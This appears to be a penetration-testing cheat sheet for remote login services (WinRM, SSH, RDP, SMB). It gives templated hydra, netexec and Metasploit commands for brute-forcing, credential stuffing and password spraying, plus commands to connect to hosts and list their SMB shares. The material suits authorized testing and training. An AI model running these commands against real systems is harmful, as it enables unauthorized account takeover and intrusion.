## Quick Reference: Protocols & Ports

| **Service** | **Default Port(s)**               | **Primary Purpose**                                      | **Brute-Force Tools**                                     | **Interactive / Access Clients**    |
| ----------- | --------------------------------- | -------------------------------------------------------- | --------------------------------------------------------- | ----------------------------------- |
| **WinRM**   | TCP `5985` (HTTP), `5986` (HTTPS) | Remote Windows management via WS-Management / SOAP / WMI | `netexec winrm`                                           | `evil-winrm`                        |
| **SSH**     | TCP `22`                          | Secure remote shell & file transfer (Linux / Windows)    | `hydra` (`ssh://`)                                        | `ssh` (OpenSSH)                     |
| **RDP**     | TCP `3389`                        | Remote GUI access to Windows hosts (TCP/UDP)             | `hydra` (`rdp://`)                                        | `xfreerdp`, Remmina                 |
| **SMB**     | TCP `445` (CIFS / Samba)          | Network file/directory sharing & printing                | `hydra` (`smb://`), Metasploit `smb_login`, `netexec smb` | `smbclient`, `netexec smb --shares` |

## WinRM & Evil-WinRM

Installation Of [NetExec](https://github.com/Pennyw0rth/NetExec):

```bash
sudo apt-get -y install netexec
netexec -h 
netexec smb -h
```

Brute-force WinRM with NetExec:

```bash
netexec winrm <target-IP> -u <user_or_list> -p <pass_or_list>
```

Install & connect with Evil-WinRM:

```bash
sudo gem install evil-winrm 
evil-winrm -i <target-IP> -u <username> -p <password>
```

## SSH

Brute-force SSH with Hydra:

```bash
hydra -L <user.list> -P <password.list> ssh://<target-IP>
```

Connect via OpenSSH:

```bash
ssh <username>@<target-IP>
```

Credential Stuffing:

```bash
hydra -C user_pass.list ssh://<target-IP>
```

## RDP

Brute-force RDP with Hydra:

```bash
hydra -L <user.list> -P <password.list> rdp://<target-IP>
```

- RDP servers can choke on heavy concurrency: use `-t 1` or `-t 4` and add `-W 1` or `-W 3` to wait between attempts.
    
- Watch for valid credentials that lack Remote Desktop rights ("account not active for remote desktop").

Connect via xFreeRDP:

```bash
xfreerdp /v:<target-IP> /u:<username> /p:<password>
```

## SMB

Brute-force SMB with Hydra:

```bash
hydra -L <user.list> -P <password.list> smb://<target-IP>
```

**Troubleshooting `[ERROR] invalid reply from target`:** Often caused by an older Hydra version struggling with SMBv3 responses. Update/recompile Hydra or switch to Metasploit.

Brute-force SMB with Metasploit (smb_login):

```bash
msfconsole -q 
use auxiliary/scanner/smb/smb_login 
set user_file <user.list> 
set pass_file <password.list> 
set rhosts <target-IP> 
run
```

Enumerate shares & permissions with NetExec:

```bash
netexec smb <target-IP> -u "<username>" -p "<password>" --shares
```

Browse/interact with a share using smbclient:

```bash
smbclient -U <username> \\\\<target-IP>\\<SHARENAME>
```

SMB Password Spraying:

```bash
netexec smb <target-IP> -u <usernames.list> -p 'ChangeMe123!'
```
